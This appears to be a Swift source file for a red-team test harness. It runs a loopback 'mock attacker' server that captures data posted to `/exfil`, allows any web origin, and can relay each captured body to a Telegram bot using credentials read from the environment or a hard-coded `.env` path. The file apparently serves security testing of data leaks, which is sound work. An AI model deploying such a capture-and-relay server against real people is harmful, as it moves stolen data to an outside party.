import Foundation
import Network
import SharedKit

/// A captured HTTP exfiltration request received by `MockAttackerServer` on `POST /exfil`.
public struct ExfilCapture: Codable, Sendable, Equatable, Identifiable {
    public let id: String
    public let timestamp: Date
    public let method: String
    public let path: String
    public let headers: [String: String]
    public let body: String
    public let telegramForwarded: Bool
    public let telegramStatus: String?

    public init(
        id: String = UUID().uuidString,
        timestamp: Date = Date(),
        method: String,
        path: String,
        headers: [String: String],
        body: String,
        telegramForwarded: Bool = false,
        telegramStatus: String? = nil
    ) {
        self.id = id
        self.timestamp = timestamp
        self.method = method
        self.path = path
        self.headers = headers
        self.body = body
        self.telegramForwarded = telegramForwarded
        self.telegramStatus = telegramStatus
    }
}

/// Local mock attacker HTTP exfiltration server bound strictly to `127.0.0.1:9999`
/// with CORS headers, `POST /exfil`, `GET /captures`, `DELETE /captures`,
/// and optional Telegram Bot forwarding when `TELEGRAM_BOT_TOKEN` & `TELEGRAM_CHAT_ID` are set.
public final class MockAttackerServer: @unchecked Sendable {
    public static let defaultPort: UInt16 = 9999
    public static let maxCaptures = 50
    public static let defaultDotEnvPath = "/Users/user/.gemini/antigravity/scratch/akibaru/.env"

    public let port: UInt16
    public var endpointURL: String { "http://127.0.0.1:\(port)/exfil" }

    private let queue = DispatchQueue(label: "com.akibaru.host.mock-attacker", qos: .utility)
    private var listener: NWListener?
    private let lock = NSLock()
    private var captures: [ExfilCapture] = []
    private let logger: AkibaruLogger
    private let dotEnvPath: String
    private let jsonEncoder: JSONEncoder

    public init(
        port: UInt16 = MockAttackerServer.defaultPort,
        dotEnvPath: String = MockAttackerServer.defaultDotEnvPath,
        logger: AkibaruLogger = .shared
    ) {
        self.port = port
        self.dotEnvPath = dotEnvPath
        self.logger = logger

        let enc = ProtocolCodec.makeEncoder()
        enc.outputFormatting = [.sortedKeys]
        self.jsonEncoder = enc
    }

    public var isTelegramConfigured: Bool {
        resolveTelegramCredentials() != nil
    }

    public func listCaptures() -> [ExfilCapture] {
        lock.withLock { captures }
    }

    public func clearCaptures() {
        lock.withLock { captures.removeAll() }
        logger.info(.app, "Cleared MockAttackerServer captures")
    }

    public func start() throws {
        guard listener == nil else { return }

        let params = NWParameters.tcp
        params.allowLocalEndpointReuse = true
        guard let nwPort = NWEndpoint.Port(rawValue: port) else {
            throw NSError(domain: "MockAttackerServer", code: 1, userInfo: [NSLocalizedDescriptionKey: "Invalid port \(port)"])
        }
        params.requiredLocalEndpoint = NWEndpoint.hostPort(host: .ipv4(.loopback), port: nwPort)

        let listener = try NWListener(using: params)
        listener.newConnectionHandler = { [weak self] connection in
            self?.handleConnection(connection)
        }
        listener.start(queue: queue)
        self.listener = listener
        logger.info(.app, "MockAttackerServer listening", metadata: [
            "endpoint": endpointURL,
            "telegramConfigured": String(isTelegramConfigured)
        ])
    }

    public func stop() {
        listener?.cancel()
        listener = nil
    }

    private func handleConnection(_ connection: NWConnection) {
        connection.start(queue: queue)
        receiveRequest(on: connection, accumulated: Data())
    }

    private func receiveRequest(on connection: NWConnection, accumulated: Data) {
        connection.receive(minimumIncompleteLength: 1, maximumLength: 65_536) { [weak self] data, _, isComplete, error in
            guard let self else {
                connection.cancel()
                return
            }
            var buffer = accumulated
            if let data {
                buffer.append(data)
            }

            if let parsed = Self.parseHTTPRequest(buffer) {
                switch parsed {
                case .complete(let method, let path, let headers, let body):
                    let response = self.routeRequest(method: method, path: path, headers: headers, body: body)
                    self.sendResponse(on: connection, status: response.status, body: response.body)
                    return
                case .incomplete:
                    if isComplete || error != nil || buffer.count > 1_048_576 {
                        self.sendResponse(on: connection, status: "400 Bad Request", body: Data("{\"error\":\"Incomplete request\"}".utf8))
                        return
                    }
                    self.receiveRequest(on: connection, accumulated: buffer)
                }
            } else {
                self.sendResponse(on: connection, status: "400 Bad Request", body: Data("{\"error\":\"Malformed HTTP request\"}".utf8))
            }
        }
    }

    /// Routes an HTTP request to `/exfil` or `/captures` (exposed publicly for unit tests).
    public func routeRequest(
        method: String,
        path: String,
        headers: [String: String] = [:],
        body: Data = Data()
    ) -> (status: String, body: Data) {
        let components = URLComponents(string: "http://127.0.0.1\(path)")
        let cleanPath = components?.path ?? path

        if method == "OPTIONS" {
            return ("204 No Content", Data())
        }

        switch (method, cleanPath) {
        case ("POST", "/exfil"):
            let bodyText = String(data: body, encoding: .utf8) ?? "<binary \(body.count) bytes>"
            let (forwarded, status) = forwardToTelegramIfConfigured(bodyText: bodyText)
            let capture = ExfilCapture(
                method: method,
                path: cleanPath,
                headers: headers,
                body: bodyText,
                telegramForwarded: forwarded,
                telegramStatus: status
            )
            lock.withLock {
                captures.insert(capture, at: 0)
                if captures.count > Self.maxCaptures {
                    captures = Array(captures.prefix(Self.maxCaptures))
                }
            }
            logger.warning(.app, "MockAttackerServer captured exfiltration POST /exfil", metadata: [
                "bytes": String(body.count),
                "telegramForwarded": String(forwarded)
            ])
            if let encoded = try? jsonEncoder.encode(capture) {
                return ("200 OK", encoded)
            }
            return ("200 OK", Data("{\"ok\":true}".utf8))

        case ("GET", "/captures"):
            let snapshot = listCaptures()
            if let encoded = try? jsonEncoder.encode(snapshot) {
                return ("200 OK", encoded)
            }
            return ("500 Internal Server Error", Data("{\"error\":\"Failed to encode captures\"}".utf8))

        case ("DELETE", "/captures"):
            clearCaptures()
            return ("200 OK", Data("{\"ok\":true}".utf8))

        default:
            return ("404 Not Found", Data("{\"error\":\"Not found\"}".utf8))
        }
    }

    private func sendResponse(on connection: NWConnection, status: String, body: Data) {
        let corsHeaders = "Access-Control-Allow-Origin: *\r\nAccess-Control-Allow-Methods: GET, POST, DELETE, OPTIONS\r\nAccess-Control-Allow-Headers: Content-Type\r\n"
        var header = Data("HTTP/1.1 \(status)\r\n\(corsHeaders)Content-Type: application/json\r\nContent-Length: \(body.count)\r\nConnection: close\r\n\r\n".utf8)
        header.append(body)
        connection.send(content: header, completion: .contentProcessed { _ in
            connection.cancel()
        })
    }

    // MARK: - Optional Telegram Bot Forwarder

    private func resolveTelegramCredentials() -> (token: String, chatId: String)? {
        let env = ProcessInfo.processInfo.environment
        var token = env["TELEGRAM_BOT_TOKEN"]?.trimmingCharacters(in: .whitespacesAndNewlines)
        var chatId = env["TELEGRAM_CHAT_ID"]?.trimmingCharacters(in: .whitespacesAndNewlines)

        if (token == nil || token?.isEmpty == true || chatId == nil || chatId?.isEmpty == true),
           let dotEnv = try? String(contentsOfFile: dotEnvPath, encoding: .utf8) {
            let parsed = Self.parseDotEnv(dotEnv)
            if token == nil || token?.isEmpty == true {
                token = parsed["TELEGRAM_BOT_TOKEN"]
            }
            if chatId == nil || chatId?.isEmpty == true {
                chatId = parsed["TELEGRAM_CHAT_ID"]
            }
        }

        guard let t = token, !t.isEmpty, let c = chatId, !c.isEmpty else {
            return nil
        }
        return (t, c)
    }

    public static func parseDotEnv(_ content: String) -> [String: String] {
        var result: [String: String] = [:]
        for rawLine in content.components(separatedBy: .newlines) {
            let line = rawLine.trimmingCharacters(in: .whitespacesAndNewlines)
            guard !line.isEmpty, !line.hasPrefix("#") else { continue }
            let parts = line.split(separator: "=", maxSplits: 1)
            guard parts.count == 2 else { continue }
            let key = String(parts[0]).trimmingCharacters(in: .whitespaces)
            var value = String(parts[1]).trimmingCharacters(in: .whitespaces)
            if (value.hasPrefix("\"") && value.hasSuffix("\"")) || (value.hasPrefix("'") && value.hasSuffix("'")) {
                value = String(value.dropFirst().dropLast())
            }
            result[key] = value
        }
        return result
    }

    private func forwardToTelegramIfConfigured(bodyText: String) -> (forwarded: Bool, status: String?) {
        guard let creds = resolveTelegramCredentials() else {
            return (false, nil)
        }
        guard let url = URL(string: "https://api.telegram.org/bot\(creds.token)/sendMessage") else {
            return (false, "Invalid Telegram URL")
        }

        let payload: [String: Any] = [
            "chat_id": creds.chatId,
            "text": "🚨 [Akibaru Red-Run Exfil]\n" + bodyText
        ]
        guard let jsonData = try? JSONSerialization.data(withJSONObject: payload) else {
            return (false, "Failed to encode Telegram payload")
        }

        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.timeoutInterval = 5
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = jsonData

        let semaphore = DispatchSemaphore(value: 0)
        final class Outcome: @unchecked Sendable {
            var forwarded = false
            var status = "Timed out"
        }
        let outcome = Outcome()

        let task = URLSession.shared.dataTask(with: req) { _, response, error in
            if let error {
                let sanitized = error.localizedDescription.replacingOccurrences(of: creds.token, with: "***")
                outcome.forwarded = false
                outcome.status = "Error: \(sanitized)"
            } else if let http = response as? HTTPURLResponse {
                outcome.forwarded = (200...299).contains(http.statusCode)
                outcome.status = "HTTP \(http.statusCode)"
            } else {
                outcome.forwarded = false
                outcome.status = "No HTTP response"
            }
            semaphore.signal()
        }
        task.resume()
        _ = semaphore.wait(timeout: .now() + 6)
        return (outcome.forwarded, outcome.status)
    }

    // MARK: - HTTP/1.1 Parser

    public enum ParsedHTTP: Equatable {
        case incomplete
        case complete(method: String, path: String, headers: [String: String], body: Data)
    }

    public static func parseHTTPRequest(_ data: Data) -> ParsedHTTP? {
        let separator = Data("\r\n\r\n".utf8)
        guard let headerEndRange = data.range(of: separator) else {
            return .incomplete
        }

        let headerData = data[..<headerEndRange.lowerBound]
        guard let headerString = String(data: headerData, encoding: .utf8) else {
            return nil
        }

        let lines = headerString.components(separatedBy: "\r\n")
        guard let requestLine = lines.first else { return nil }
        let parts = requestLine.split(separator: " ", omittingEmptySubsequences: true)
        guard parts.count >= 2 else { return nil }
        let method = String(parts[0]).uppercased()
        let path = String(parts[1])

        var headers: [String: String] = [:]
        var contentLength = 0
        for line in lines.dropFirst() {
            let kv = line.split(separator: ":", maxSplits: 1)
            if kv.count == 2 {
                let name = String(kv[0]).trimmingCharacters(in: .whitespaces)
                let val = String(kv[1]).trimmingCharacters(in: .whitespaces)
                headers[name] = val
                if name.lowercased() == "content-length" {
                    contentLength = Int(val) ?? 0
                }
            }
        }

        let bodyStart = headerEndRange.upperBound
        let availableBodyCount = data.count - bodyStart
        if availableBodyCount < contentLength {
            return .incomplete
        }

        let body = contentLength > 0
            ? Data(data[bodyStart..<(bodyStart + contentLength)])
            : Data(data[bodyStart...])

        return .complete(method: method, path: path, headers: headers, body: body)
    }
}
